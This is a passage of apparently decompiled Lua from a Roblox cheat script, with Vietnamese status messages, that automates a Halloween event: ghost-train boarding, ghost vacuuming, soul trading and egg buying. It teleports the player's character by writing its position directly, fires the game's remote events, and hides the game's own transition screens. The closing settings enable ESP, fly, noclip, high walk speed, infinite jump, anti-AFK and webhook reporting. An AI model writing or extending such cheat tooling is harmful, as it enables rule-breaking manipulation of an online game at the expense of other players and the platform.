	if not v then
		local v3 = v2
		local Board = tbl19.Prompt("Board")

		if Board then
			tbl19.UsePrompt(Board)
		end

		tbl19.Boards = (tbl19.Boards or 0) + 1
		local v4 = tbl19
		local v5 = tostring
		local v6 = v3
		local v7, v8, str

		if v6 then
			v7 = v4
			v8 = v5
			str = v6
		else
			v7 = v4
			v8 = v5
			str = "lên tàu hụt"
		end

		v7.TrainNote = v8(str)

		if tbl19.Boards >= 4 then
			tbl19.Boards = 0
			tbl19.Until.Train = os.clock() + 60
		end
	end

	task.wait(1)
	tbl19.TrainPoll()
	return true
end

tbl19.TrainGhost = function(arg)
	local v, v2, v3 = pairs(tbl19.TrainGhosts or {})
	local v4 = nil
	local n = -math.huge

	for _, v7 in v, v2, v3 do
		local flag = type(v7) == "table"
		local frame, v8, v9, v10, v11

		if flag then
			frame = v7.Frame
		else
			frame = flag
		end

		local v12, v13, v14, v15, v16

		if frame then
			local v17 = frame

			frame = v7.Id == tbl19.TrainTarget
			v12 = v17
		else
			v12 = frame
		end

		local flag2 = typeof(v12) == "CFrame"
		local n4, v17, v18, v19, v20

		if flag2 then
			if frame then
				frame = 100000
			end

			if not frame then
				frame = 0
			end

			local v21 = tbl19.GhostRank[v7.Tier]
			local n5, v22, v23, v24, v25

			if v21 then
				n5 = v21
			else
				n5 = 1
			end

			n4 = frame + n5 * 1000 - (v12.Position - arg.Position).Magnitude
		else
			n4 = flag2
		end

		if n4 and n4 > n then
			v4 = v7
			n = n4
		end
	end

	tbl19.TrainTarget = v4 and v4.Id
	return v4
end

tbl19.GhostFrame = function(arg)
	local v = pairs
	local trainGhosts = tbl19.TrainGhosts or {}

	for _, trainGhost in v(trainGhosts) do
		if type(trainGhost) == "table" and trainGhost.Id == arg and typeof(trainGhost.Frame) == "CFrame" then
			return trainGhost.Frame.Position
		end
	end

	return nil
end

tbl19.Crowd = function(arg, arg2)
	local v, v2, v3 = pairs(tbl19.TrainGhosts or {})
	local huge = math.huge

	for _, v4 in v, v2, v3 do
		if type(v4) == "table" and v4.Id ~= arg2 and typeof(v4.Frame) == "CFrame" then
			huge = math.min(huge, (v4.Frame.Position - arg).Magnitude)
		end
	end

	return huge
end

tbl19.GhostSpot = function(arg, arg2, arg3)
	local sin = math.sin
	local vector = Vector3.new(math.cos(arg2), 0, sin(arg2))
	local hit = Workspace:Raycast(arg, vector * 17, arg3)
	local n

	if hit then
		n = hit.Distance - 3
	else
		n = 17
	end

	if n < 8 then
		return nil
	end
	local n2 = arg + vector * n
	local hit2 = Workspace:Raycast(n2 + Vector3.new(0, 4, 0), Vector3.new(0, -24, 0), arg3)

	if not hit2 then
		return nil
	end

	local v = n
	local vector2 = Vector3.new(n2.X, hit2.Position.Y + 3, n2.Z)
	if math.abs(vector2.Y - arg.Y) > 6 then
		return nil
	end
	local v2 = vector2
	if Workspace:Raycast(v2, arg - v2, arg3) then
		return nil
	end
	return v2, 17 - v
end

tbl19.SafeSpot = function(arg, arg2, arg3)
	local raycastParams = RaycastParams.new()
	raycastParams.FilterType = Enum.RaycastFilterType.Exclude
	raycastParams.FilterDescendantsInstances = { tbl6.Character() }
	raycastParams.RespectCanCollide = true
	local n = -math.huge
	local v = nil
	local n2 = 11
	local n3 = 1

	local n5 = -1 + n3
	local n6 = -1 + n3

	while true do
		local v2 = raycastParams
		local v3 = n
		local v4 = v
		local v5 = v2
		local v6, v7 = tbl19.GhostSpot(arg, n6 * 3.1415926535897931 / 6, v5)

		if v6 then
			local v8 = v3
			local v9 = n2
			local v10 = n3

			raycastParams = v5
			local v12 = v8
			local v13 = v6
			local v14 = n5
			local v15 = v9
			local v16 = v10

			local n7 = (v13 - arg3.Position).Magnitude * 0.05
			local n8 = math.min(tbl19.Crowd(v13, arg2), 60) - n7 - v7 * 2

			if n8 > v12 then
				n = n8
				v = v13
				n5 = v14
				n2 = v15
				n3 = v16
			else
				local v18 = v4
				n = v12
				v = v18
				n5 = v14
				n2 = v15
				n3 = v16
			end
		else
			local v8 = v3
			local v9 = v4
			raycastParams = v5
			n = v8
			v = v9
		end

		local v8 = n5

		if n5 + n3 <= n2 then
			n5 += n3
			n6 = v8 + n3
			continue
		end

		break
	end

	return v
end

tbl19.Vacuum = function(D)
	local j = tbl19.Tool("GhostVacuum", true)
	if j then
		tbl19.Equip(j)
	end
	j = tbl6.Root()
	local Y = j and tbl19.TrainGhost(j)
	if not Y then
		tbl19.Note("AutoTrain", "Ch\225\187\157 ma xu\225\186\165t hi\225\187\135n")
		tbl19.StopSuck("RE/TrainEvent/Suction")
		task.wait(0.3)
		return
	end
	tbl19.Note(
		"AutoTrain",
		string.format("H\195\186t ma %s (%s/%s)", tostring(Y.Tier), tostring(D.Captured or 0), tostring(D.Goal or "?"))
	)
	D = os.clock()
	local N
	local o, E = 0
	while true do
		local i = os.clock() - D < 1.5 and tbl19.On("AutoTrain")
		if not i then
			break
		end
		i = tbl19.GhostFrame(Y.Id)
		j = tbl6.Root()
		if i then
			if not j then
				tbl19.TrainTarget = nil
				return
			end
		else
			tbl19.TrainTarget = nil
			return
		end
		tbl19.CloneAt = os.clock()
		if (if N then os.clock() - o > 1 else not N) or (i - E).Magnitude > 6 then
			N, o, E = (tbl19.SafeSpot(i, Y.Id, j)), os.clock(), i
		end
		if not N then
			tbl19.Note(
				"AutoTrain",
				"Ma n\225\186\177m s\195\161t t\198\176\225\187\157ng, ch\225\187\157 n\195\179 ra ch\225\187\151 tho\195\161ng"
			)
			task.wait(0.2)
			return
		end
		if tbl7.Swapped() then
			j.CFrame = CFrame.lookAt(N, Vector3.new(i.X, N.Y, i.Z))
			j.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
			tbl19.Suck("RE/TrainEvent/Suction")
			RunService.Heartbeat:Wait()
		else
			local D = tbl6.Humanoid()
			if not D then
				return
			end
			D:MoveTo(N)
			task.wait(0.1)
		end
	end
end

tbl19.Trade = function(arg)
	local OpenSoulShop = tbl19.Prompt("OpenSoulShop")

	if OpenSoulShop then
		OpenSoulShop = OpenSoulShop.Parent and tbl19.Pos(OpenSoulShop.Parent)
	end

	if OpenSoulShop then
		tbl19.Go(OpenSoulShop + Vector3.new(0, 2, 0))
	end

	tbl19.Note("AutoTrain", "Đổi linh hồn")
	tbl3.Invoke("RF/TrainEvent/Action", 6, "OpenSoulShop")
	local Action, v, v2 = tbl3.Invoke("RF/TrainEvent/Action", 6, "TradeSouls", arg.Cost)
	local v3 = tbl19
	local v4, trainNote

	if v then
		v4 = v3
		trainNote = "đã đổi linh hồn"
	else
		v4 = v3
		trainNote = tostring(v2)
	end

	v4.TrainNote = trainNote
	task.wait(0.5)
	tbl19.TrainPoll()
end

tbl19.Town = function(arg)
	local invasion

	if type(arg.Invasion) == "table" then
		invasion = arg.Invasion or {}
	else
		invasion = {}
	end

	if invasion.VacuumOwned ~= true and not tbl19.Tool("GhostVacuum", true) then
		local PickupVacuum = tbl19.Prompt("PickupVacuum")
		tbl19.Note("AutoTrain", "Nhặt máy hút ma")

		if PickupVacuum then
			tbl19.UsePrompt(PickupVacuum)
		end

		task.wait(0.5)
		return
	end

	if invasion.Phase == "Active" then
		tbl19.Vacuum(invasion)
		return
	end
	tbl19.StopSuck("RE/TrainEvent/Suction")

	if invasion.Phase == "Warmup" then
		tbl19.Note("AutoTrain", "Ma sắp tới")
		task.wait(0.5)
		return
	end

	local soulShop = arg.SoulShop

	if
		tbl.TrainTradeSouls
		and type(soulShop) == "table"
		and soulShop.Enabled ~= false
		and (tonumber(soulShop.Souls) or 0) >= (tonumber(soulShop.Cost) or math.huge)
	then
		tbl19.Trade(soulShop)
		return
	end

	if tbl.TrainReturn then
		tbl19.Note("AutoTrain", "Về nhà")
		local Action, v = tbl3.Invoke("RF/TrainEvent/Action", 6, "Return")
		local flag = not v
		local Return

		if v then
			Return = flag
		else
			Return = tbl19.Prompt("Return")
		end

		if Return then
			tbl19.UsePrompt(Return)
		end
	end

	task.wait(1)
	tbl19.TrainPoll()
end

tbl19.TrainStep = function()
	local train = tbl19.Train

	if type(train) ~= "table" then
		return false
	end

	local attribute = Players.LocalPlayer:GetAttribute("TrainEventPhase") or train.Phase

	if attribute ~= "Home" and attribute ~= nil then
		local v

		if attribute == "Town" then
			if train.TravelBusy ~= true then
				if tbl19.KeyTurn() then
					return false
				end
				tbl19.Town(train)
				return true
			end

			v = attribute
		else
			v = attribute
		end

		tbl19.StopSuck("RE/TrainEvent/Suction")
		tbl19.Note("AutoTrain", "Tàu đang chạy: " .. tostring(v))
		task.wait(0.5)
		return true
	end

	tbl19.StopSuck("RE/TrainEvent/Suction")
	if tbl19.TrainOpen(train) then
		return tbl19.Board(train)
	end
	return false
end

tbl19.TrainRun = function()
	local now = os.clock()

	while os.clock() - now < 50 do
		if tbl19.On("AutoTrain") then
			if tbl6.Alive() then
				if tbl19.TrainStep() then
					continue
				end
				return
			end

			break
		end

		break
	end
end

tbl19.BuyEgg = function()
	local HalloweenDimensionEgg = tbl4.Require("Data.HalloweenDimensionEgg")
	local n

	if type(HalloweenDimensionEgg) == "table" then
		n = tonumber(HalloweenDimensionEgg.Price) or 2250
	else
		n = 2250
	end

	local n2 = tonumber(tbl5.Get().HalloweenTokens) or 0

	if n2 < n then
		local format = tbl4.Format
		tbl19.Note("AutoHalloweenBuyEgg", string.format("Cần %s kẹo (%s)", tbl4.Format(n), format(n2)))
		return
	end

	if tbl19.Full() then
		tbl19.Note("AutoHalloweenBuyEgg", "Túi trứng đầy")
		return
	end
	local n3 = math.floor(tonumber(tbl.HalloweenBuyLimit) or 0)

	if n3 > 0 and (tbl19.Bought or 0) >= n3 then
		tbl19.Note("AutoHalloweenBuyEgg", "Đã mua đủ " .. n3 .. " trứng")
		return
	end

	local AskBuyEgg, v, v2 = tbl3.Invoke("RF/HalloweenDimension/AskBuyEgg", 8)
	local v3 = tbl19
	local bought = tbl19.Bought
	local v4, v5, v6, n4

	if bought then
		v4 = v
		v5 = v2
		v6 = v3
		n4 = bought
	else
		v4 = v
		v5 = v2
		v6 = v3
		n4 = 0
	end

	local n5

	if v4 then
		n5 = 1
	else
		n5 = 0
	end

	v6.Bought = n4 + n5
	local note = tbl19.Note
	local v7, str

	if v4 then
		v7 = note
		str = "Đã mua " .. tbl19.Bought .. " trứng"
	else
		local v8 = v5
		local v9 = note
		local v10 = tostring
		local str2, v11

		if v8 then
			local v12 = v10
			str2 = v8
			local v13 = v9
			v11 = v12
			v7 = v13
		else
			v7 = v9
			v11 = v10
			str2 = "Mua hụt"
		end

		str = v11(str2)
	end

	v7("AutoHalloweenBuyEgg", str)
end

tbl19.HideCover = function()
	local playerGui = Players.LocalPlayer:FindFirstChildOfClass("PlayerGui")

	if playerGui then
		if not tbl.HideTransitions then
			return
		end

		local v, v2, v3 = ipairs({ "HalloweenTransition", "PlayVideo" })

		for _, v6 in v, v2, v3 do
			local v7 = playerGui:FindFirstChild(v6)

			if v7 then
				local v11 = v7

				if v11:IsA("ScreenGui") then
					tbl19.Cover(v11)
				end
			end
		end

		return
	end
end

tbl19.Covers = setmetatable({}, { __mode = "k" })

tbl19.Cover = function(arg)
	if arg.Enabled then
		arg.Enabled = false
	end

	if tbl19.Covers[arg] then
		return
	end
	tbl19.Covers[arg] = true

	tbl2.Connect(arg:GetPropertyChangedSignal("Enabled"), function()
		if tbl.HideTransitions then
			if not arg.Enabled then
				return
			end

			arg.Enabled = false
			return
		end
	end)
end

tbl19.Wants = function()
	if tbl19.On("AutoHalloweenEggs") then
		return true
	end

	if tbl19.On("AutoHalloweenMonsters") then
		return true
	end

	if tbl19.On("AutoFish") and tbl19.Spot() == "Halloween" then
		return true
	end

	if tbl19.On("AutoPumpkinMoon") and tbl19.PumpkinLive() then
		return true
	end

	if tbl19.On("AutoGhostDog") and tbl19.Dog() < 4 then
		return true
	end

	if tbl19.On("AutoPumpkinBoss") and tbl19.InArena() then
		return true
	end

	return tbl19.On("AutoManorKey") and tbl19.Manor().GateUnlocked ~= true and tbl19.HasKey()
end

tbl19.BestInside = function()
	local n = -1
	local v, v2, v3 = ipairs(tbl2.Jobs)

	for _, v6 in v, v2, v3 do
		if v6.Inside and v6.Priority > n then
			local ok, result = pcall(v6.Ready)
			local v7, v8, v9, v10, flag

			if ok then
				flag = result == true
			else
				flag = ok
			end

			flag = flag and v6.Priority

			if flag then
				n = flag
			end
		end
	end

	return n
end

tbl19.Foreign = function(arg)
	local v, v2, v3 = ipairs(tbl2.Jobs)

	for _, v6 in v, v2, v3 do
		if v6.Halloween then
			continue
		end
		local priority = v6.Priority
		local n3, v7, v8, v9, v10

		if priority then
			n3 = priority
		else
			n3 = 0
		end

		if n3 > arg then
			local ok, result = pcall(v6.Ready)

			if ok then
				if result == true then
					return true
				end

				continue
			end

			continue
		end
	end

	return false
end

tbl19.ShouldLeave = function()
	if not tbl19.Inside() then
		return false
	end

	if tbl19.Carrying() then
		return false
	end

	if tbl19.InArena() then
		return false
	end

	if os.clock() < (tbl19.Until.Leave or 0) then
		return false
	end

	if tbl19.Entered and not tbl19.Wants() then
		return true
	end

	local v = tbl19.BestInside()

	if v >= 0 then
		local enteredAt = tbl19.EnteredAt
		if os.clock() - enteredAt < 30 then
			return false
		end
	end

	return tbl19.Foreign(v)
end

tbl19.WantsSwap = function()
	if os.clock() - (tbl19.CloneAt or 0) < 3 then
		return true
	end
	return tbl19.Hopping == true or tbl.HalloweenDropHop == true and tbl19.Carrying() and tbl19.Inside()
end

tbl19.Compose = function()
	local v = tbl5.Get()
	local serverTimeNow = Workspace:GetServerTimeNow()
	local tbl26 = {}
	local insert = table.insert
	local format = tbl4.Format
	local num = tonumber(v.HalloweenTokens)
	local v2, v3, n

	if num then
		v2 = insert
		v3 = format
		n = num
	else
		v2 = insert
		v3 = format
		n = 0
	end

	v2(tbl26, "Kẹo ngô: " .. v3(n) .. " · Đang làm: " .. tostring(tbl2.Job or "rảnh"))

	if tbl19.Open() then
		if tbl19.Inside() then
			table.insert(
				tbl26,
				string.format(
					"Trong chiều không gian · %d trứng · %d mất · %d quái",
					tbl19.Delivered,
					tbl19.Lost,
					tbl19.Kills
				)
			)
		else
			local insert2 = table.insert
			local str

			if tbl19.Eligible() then
				str = "Chiều không gian: sẵn sàng vào"
			else
				str = "Chiều không gian: cần 2.5M tốc độ"
			end

			insert2(tbl26, str)
		end
	else
		table.insert(tbl26, "Chiều không gian: chưa mở")
	end

	local v4 = tbl19.NightIn()
	local attribute = Workspace:GetAttribute("HalloweenWorldEvent")
	local num2 = tonumber(Workspace:GetAttribute("HalloweenWorldEventEndsAt"))
	local v5, v6, str

	if v4 == 0 then
		v5 = attribute
		v6 = num2
		str = "Đang đêm"
	else
		local v7 = num2
		local v8 = v4
		local v9 = attribute
		v6 = v7
		v5 = v9

		if v8 < math.huge then
			str = "Đêm sau " .. tbl19.Clock(v8)
		else
			str = "Đêm: ?"
		end
	end

	local v7, v8, str2, str3, v9, v10, str4, str5

	if v5 == "PumpkinMoon" then
		if v5 == "PumpkinMoon" then
			v7 = v6
			v8 = str
			str2 = "Trăng Bí Ngô"
		else
			v7 = v6
			v8 = str
			str2 = "Trăng Máu"
		end

		if v7 then
			str3 = " còn " .. tbl19.Clock(v7 - serverTimeNow)
			v9 = v8
			v10 = str2
			str4 = str3
		else
			v9 = v8
			v10 = str2
			str4 = ""
		end

		str5 = v9 .. " · " .. v10 .. str4
	elseif v5 == "BloodMoon" then
		if v5 == "PumpkinMoon" then
			v7 = v6
			v8 = str
			str2 = "Trăng Bí Ngô"
		else
			v7 = v6
			v8 = str
			str2 = "Trăng Máu"
		end

		if v7 then
			str3 = " còn " .. tbl19.Clock(v7 - serverTimeNow)
			v9 = v8
			v10 = str2
			str4 = str3
		else
			v9 = v8
			v10 = str2
			str4 = ""
		end

		str5 = v9 .. " · " .. v10 .. str4
	else
		str5 = str
	end

	table.insert(tbl26, str5)
	local v11, v12 = tbl19.Dog()
	local insert2 = table.insert
	local v13 = tbl19.DogStages[v11 + 1]
	local v14, str6

	if v13 then
		v14 = insert2
		str6 = v13
	else
		str6 = tostring(v11)
		v14 = insert2
	end

	local str7

	if v12.Ticket then
		str7 = " · có vé tàu"
	else
		str7 = ""
	end

	v14(tbl26, "Chó Ma: " .. str6 .. str7)
	local train = tbl19.Train
	local str8 = "Tàu Ma: tới sau " .. tbl19.Clock(math.ceil(serverTimeNow / 1800) * 1800 - serverTimeNow)
	local str9, v15

	if type(train) == "table" then
		str9 = str8
		v15 = train

		if tbl19.TrainOpen(v15) then
			local v16 = v15
			local clock = tbl19.Clock
			local num3 = tonumber(v16.DepartureAt)
			local v17, v18

			if num3 then
				v17 = clock
				v18 = num3
			else
				v17 = clock
				v18 = serverTimeNow
			end

			str9 = "Tàu Ma: đang đón khách, chạy sau " .. v17(v18 - serverTimeNow)
		elseif type(v15) == "table" then
			if v15.Phase and v15.Phase ~= "Home" then
				str9 = "Tàu Ma: " .. tostring(v15.Phase)
			end
		end
	else
		str9 = str8
		v15 = train

		if type(v15) == "table" and v15.Phase and v15.Phase ~= "Home" then
			str9 = "Tàu Ma: " .. tostring(v15.Phase)
		end
	end

	local insert3 = table.insert
	local str10

	if tbl19.TrainNote then
		str10 = " (" .. tbl19.TrainNote .. ")"
	else
		str10 = ""
	end

	insert3(tbl26, str9 .. str10)
	local v16 = tbl19.GhostState()
	local attribute2 = v16 and v16:GetAttribute("Phase")

	if attribute2 and attribute2 ~= "None" then
		table.insert(tbl26, "Ghouler: " .. tostring(attribute2))
	end

	local v17 = tbl19.Arena()

	if v17 then
		local insert4 = table.insert
		local v18 = tostring
		local attribute3 = v17:GetAttribute("Phase")
		local v19, v20, str11

		if attribute3 then
			v19 = insert4
			v20 = v18
			str11 = attribute3
		else
			v19 = insert4
			v20 = v18
			str11 = "?"
		end

		v19(tbl26, "Bí Ngô Vương: " .. v20(str11))
	end

	if tbl19.Fished > 0 then
		local insert4 = table.insert
		local fished = tbl19.Fished
		local str11

		if tbl19.FishNote then
			str11 = " · " .. tbl19.FishNote
		else
			str11 = ""
		end

		insert4(tbl26, "Câu cá: " .. fished .. str11)
	end

	if tbl19.On("AutoManorKey") then
		local insert4 = table.insert
		local v18, str11

		if tbl19.Manor().GateUnlocked == true then
			v18 = insert4
			str11 = "đã mở"
		else
			v18 = insert4

			if tbl19.HasKey() then
				str11 = "có chìa, chờ mở cửa"
			else
				str11 = "đang câu chìa (" .. tbl19.KeyCasts .. " con)"
			end
		end

		v18(tbl26, "Dinh thự: " .. str11)
	end

	tbl19.Text = table.concat(tbl26, "\n")
end

tbl19.Show = function(arg, arg2)
	if tbl19.Shown[arg] == arg2 then
		return
	end
	local v = tbl25.Elements[arg]

	if v then
		if type(v.Status) ~= "function" then
			return
		end

		tbl19.Shown[arg] = arg2
		pcall(v.Status, arg2)
		return
	end
end

tbl19.Push = function()
	task.spawn(tbl19.Compose)
	local D = tbl19.Paragraph
	if D and tbl19.Shown.Paragraph ~= tbl19.Text then
		tbl19.Shown.Paragraph = tbl19.Text
		pcall(function()
			D.SetDesc(tbl19.Text)
		end)
	end
	if tbl.AutoHalloweenStack and tbl2.Job then
		tbl19.Notes.AutoHalloweenStack = tbl2.Job
	end
	local D, S = pairs, tbl19.Notes
	for M, a in D(S) do
		tbl19.Show(M, a)
	end
end

tbl19.Manual = function(arg)
	tbl7.Cancel()

	if arg then
		tbl19.Until.Enter = nil
		tbl19.Enter()
		tbl19.Entered = false
		return
	end

	tbl19.Leave()
end

tbl25.After.HideTransitions = function()
	tbl19.HideCover()
end

tbl25.After.AutoGhostBoss = function(arg)
	if arg then
		return
	end
	tbl19.StopSuck("RE/GhostBoss/Suction")
end

tbl25.After.AutoTrain = function(arg)
	if arg then
		return
	end
	tbl19.StopSuck("RE/TrainEvent/Suction")
end

tbl25.After.PumpkinShield = function(arg)
	if arg then
		return
	end
	tbl19.Shield(false)
end

tbl25.After.AutoHalloweenStack = function(arg)
	if arg then
		return
	end
	tbl7.Cancel()
	tbl19.StopSuck("RE/GhostBoss/Suction")
	tbl19.StopSuck("RE/TrainEvent/Suction")
end

tbl2.JobKeys = tbl2.JobKeys or {}
tbl2.JobKeys.AutoHalloweenMonsters = "Săn quái"
tbl2.JobKeys.AutoFish = "Câu cá"
tbl2.JobKeys.AutoPumpkinMoon = "Trăng Bí Ngô"
tbl2.JobKeys.AutoPumpkinBoss = "Bí Ngô Vương"
tbl2.JobKeys.AutoGhostBoss = "Ghouler"
tbl2.JobKeys.AutoTrain = "Tàu Ma"
tbl2.JobKeys.AutoGhostDog = "Chó Ma"
tbl2.JobKeys.AutoManorKey = "Chìa dinh thự"
tbl2.TeleportGuards = tbl2.TeleportGuards or {}
table.insert(tbl2.TeleportGuards, tbl19.Busy)
table.insert(tbl2.SwapNeeds, tbl19.WantsSwap)

local tbl26 = {
	Name = "Trú đêm",
	Priority = 98,
	Halloween = true,
	Ready = function()
		local flag = tbl19.Inside()

		if flag then
			local v = tbl19.Carrying()
			local flag2 = not v

			if v then
				flag = flag2
			else
				local v2 = tbl19.InArena()
				local flag3 = not v2

				if v2 then
					flag = flag3
				else
					flag = tbl19.Wants() and tbl19.NightIn() < 4
				end
			end
		end

		return flag
	end,
	Run = tbl19.Shelter,
}

local tbl27 = {
	Name = "Rời chiều không gian",
	Priority = 97,
	Halloween = true,
	Ready = tbl19.ShouldLeave,
	Run = tbl19.Leave,
}

local tbl28 = { Name = "Ghouler", Priority = 90, Halloween = true, Ready = tbl19.GhostReady, Run = tbl19.GhostStep }

local tbl29 = {
	Name = "Bí Ngô Vương",
	Priority = 86,
	Halloween = true,
	Inside = true,
	Ready = tbl19.BossReady,
	Run = tbl19.BossStep,
}

local tbl30 = { Name = "Tàu Ma", Priority = 80, Halloween = true, Ready = tbl19.TrainReady, Run = tbl19.TrainRun }

local tbl31 = {
	Name = "Trăng Bí Ngô",
	Priority = 75,
	Halloween = true,
	Inside = true,
	Ready = function()
		return tbl19.On("AutoPumpkinMoon") and tbl19.PumpkinLive() and tbl19.CanInside()
	end,
	Run = tbl19.PumpkinRun,
}

local tbl32 = {
	Name = "Chó Ma",
	Priority = 54,
	Halloween = true,
	Inside = true,
	Ready = tbl19.DogReady,
	Run = tbl19.DogStep,
}

local tbl33 = {
	Name = "Quái Trăng Máu",
	Priority = 52,
	Halloween = true,
	Inside = true,
	Ready = function()
		local AutoHalloweenMonsters = tbl19.On("AutoHalloweenMonsters")

		if AutoHalloweenMonsters then
			AutoHalloweenMonsters = Workspace:GetAttribute("HalloweenWorldEvent") == "BloodMoon"

			if AutoHalloweenMonsters then
				AutoHalloweenMonsters = os.clock() >= (tbl19.Until.Hunt or 0)

				if AutoHalloweenMonsters then
					AutoHalloweenMonsters = tbl19.CanInside()

					if AutoHalloweenMonsters then
						local v = tbl19.Inside()
						local flag = not v

						if v then
							AutoHalloweenMonsters = tbl19.Monster() ~= nil
						else
							AutoHalloweenMonsters = flag
						end
					end
				end
			end
		end

		return AutoHalloweenMonsters
	end,
	Run = tbl19.Hunt,
}

local tbl34 = {
	Name = "Chìa dinh thự",
	Priority = 51,
	Halloween = true,
	Inside = true,
	Ready = tbl19.ManorReady,
	Run = tbl19.ManorStep,
}

local tbl35 = {
	Name = "Săn quái",
	Priority = 45,
	Halloween = true,
	Inside = true,
	Ready = function()
		local AutoHalloweenMonsters = tbl19.On("AutoHalloweenMonsters")

		if AutoHalloweenMonsters then
			AutoHalloweenMonsters = os.clock() >= (tbl19.Until.Hunt or 0)

			if AutoHalloweenMonsters then
				AutoHalloweenMonsters = tbl19.CanInside()

				if AutoHalloweenMonsters then
					local v = tbl19.Inside()
					local flag = not v

					if v then
						AutoHalloweenMonsters = tbl19.Monster() ~= nil
					else
						AutoHalloweenMonsters = flag
					end
				end
			end
		end

		return AutoHalloweenMonsters
	end,
	Run = tbl19.Hunt,
}

local tbl36 = {
	Name = "Câu cá",
	Priority = 44,
	Halloween = true,
	Inside = true,
	Ready = tbl19.FishReady,
	Run = tbl19.Fish,
}

local tbl37 = {
	Name = "Chờ trứng",
	Priority = 41,
	Halloween = true,
	Inside = true,
	Ready = function()
		local AutoHalloweenEggs = tbl19.On("AutoHalloweenEggs")

		if AutoHalloweenEggs then
			AutoHalloweenEggs = tbl.HalloweenEggCamp

			if AutoHalloweenEggs then
				local v = tbl19.Full()
				local flag = not v

				if v then
					AutoHalloweenEggs = flag
				else
					AutoHalloweenEggs = tbl19.CanInside()
				end
			end
		end

		return AutoHalloweenEggs
	end,
	Run = tbl19.Camp,
}

for _, v in ipairs({
	{
		Name = "Giao trứng Halloween",
		Priority = 99,
		Halloween = true,
		Ready = function()
			return tbl19.Inside() and tbl19.Carrying()
		end,
		Run = tbl19.Deliver,
	},
	tbl26,
	tbl27,
	tbl28,
	tbl29,
	tbl30,
	tbl31,
	{
		Name = "Royal Mimic",
		Priority = 55,
		Halloween = true,
		Inside = true,
		Ready = function()
			local AutoHalloweenEggs = tbl19.On("AutoHalloweenEggs")

			if AutoHalloweenEggs then
				AutoHalloweenEggs = tbl.HalloweenRoyal

				if AutoHalloweenEggs then
					local v = tbl19.Full()
					local flag = not v

					if v then
						AutoHalloweenEggs = flag
					else
						AutoHalloweenEggs = tbl19.CanInside() and tbl19.EggLive(true)
					end
				end
			end

			return AutoHalloweenEggs
		end,
		Run = function()
			tbl19.EggStep(true)
		end,
	},
	tbl32,
	{
		Name = "Trứng Halloween",
		Priority = 53,
		Halloween = true,
		Inside = true,
		Ready = function()
			local AutoHalloweenEggs = tbl19.On("AutoHalloweenEggs")

			if AutoHalloweenEggs then
				local v = tbl19.Full()
				local flag = not v

				if v then
					AutoHalloweenEggs = flag
				else
					AutoHalloweenEggs = tbl19.CanInside() and tbl19.EggLive(false)
				end
			end

			return AutoHalloweenEggs
		end,
		Run = function()
			tbl19.EggStep(false)
		end,
	},
	tbl33,
	tbl34,
	tbl35,
	tbl36,
	tbl37,
}) do
	table.insert(tbl2.Jobs, v)
end

local tbl38 = {
	Name = "Mua trứng Halloween",
	Interval = 3,
	Ready = function()
		return tbl19.On("AutoHalloweenBuyEgg")
	end,
	Run = tbl19.BuyEgg,
}

local tbl39 = {
	Name = "Thông thạo Bí Ngô",
	Interval = 10,
	Ready = function()
		return tbl19.On("AutoPumpkinMastery") and tbl19.Inside()
	end,
	Run = tbl19.ClaimMastery,
}

local tbl40 = {
	Name = "Quà Bí Ngô",
	Interval = 0.25,
	Ready = function()
		return tbl19.InArena() and next(tbl19.Drops) ~= nil
	end,
	Run = tbl19.CollectDrops,
}

for _, v in ipairs({
	{
		Name = "Cổng Halloween",
		Interval = 1,
		Ready = function()
			return true
		end,
		Run = function()
			tbl7.GuardPortal()
			tbl19.HideCover()
		end,
	},
	{
		Name = "Tàu Ma trạng thái",
		Interval = 5,
		Ready = function()
			local AutoTrain = tbl19.On("AutoTrain")

			if not AutoTrain then
				AutoTrain = os.clock() >= (tbl19.Until.TrainPeek or 0)
			end

			return AutoTrain
		end,
		Run = function()
			tbl19.Until.TrainPeek = os.clock() + 30
			tbl19.TrainPoll()
		end,
	},
	tbl38,
	tbl39,
	tbl40,
	{
		Name = "Khiên Bí Ngô",
		Interval = 2,
		Ready = function()
			return true
		end,
		Run = function()
			tbl19.Shield(tbl19.InArena() and tbl.PumpkinShield == true and tbl19.On("AutoPumpkinBoss"))
		end,
	},
}) do
	table.insert(tbl2.Chores, v)
end

tbl19.Listen()
tbl.EggEsp = false
tbl.EspEggLimit = 60
tbl.PlayerEsp = false
tbl.GuardEsp = false
tbl.TrapEsp = false
tbl.PlotEsp = false
tbl.HalloweenEsp = false
tbl.Fly = false
tbl.FlySpeed = 120
tbl.Noclip = false
tbl.WalkSpeedOn = false
tbl.WalkSpeed = 300
tbl.JumpPowerOn = false
tbl.JumpPower = 100
tbl.InfiniteJump = false
tbl.AntiRagdoll = false
tbl.AntiAfk = true
tbl.AutoHitBat = false
tbl.AntiHitBat = false
tbl.Optimizer = false
tbl.HidePets = false
tbl.HideOthers = false
tbl.NoRender = false
tbl.FpsCapOn = false
tbl.FpsCap = 60
tbl.ShowStats = false
tbl.AutoRejoin = false
tbl.AutoReload = true
tbl.JoinJobId = ""
tbl.WebhookUrl = ""
tbl.WebhookOn = false
tbl.WebhookPing = false
tbl.WebhookRarity = "Mythic"
tbl.WebhookSpawns = false
tbl.WebhookSpawnRarity = "Secret"
tbl.WebhookSummary = true
tbl.WebhookMinutes = 30
tbl.WebhookErrors = true
tbl20.Entries = {}
tbl20.Tints = {}
tbl20.Speeds = {}
tbl20.Signs = setmetatable({}, { __mode = "k" })
tbl20.Ids = setmetatable({}, { __mode = "k" })
tbl20.Serial = 0
tbl20.Tick = 0
tbl20.CacheAt = 0

tbl20.Colors = {
	Target = Color3.new(1, 0.84313726425170898, 0.35294118523597717),
	Player = Color3.new(0.92156863212585449, 0.92156863212585449, 0.94117647409439087),
	Carrier = Color3.new(1, 0.31372550129890442, 0.31372550129890442),
	Guard = Color3.new(1, 0.66666668653488159, 0.15686275064945221),
	Danger = Color3.new(1, 0.23529411852359772, 0.23529411852359772),
	Trap = Color3.new(1, 0.23529411852359772, 0.78431373834609985),
	Plot = Color3.new(0.47058823704719543, 0.7450980544090271, 1),
	Mine = Color3.new(0.35294118523597717, 0.90196079015731812, 0.54901963472366333),
	Royal = Color3.new(1, 0.78431373834609985, 0.15686275064945221),
	Zone3 = Color3.new(0.78431373834609985, 0.35294118523597717, 1),
	Zone2 = Color3.new(1, 0.50980395078659058, 0.15686275064945221),
	Zone1 = Color3.new(0.47058823704719543, 0.90196079015731812, 0.47058823704719543),
}

tbl20.Container = function()
	if tbl20.Folder and tbl20.Folder.Parent then
		return tbl20.Folder
	end

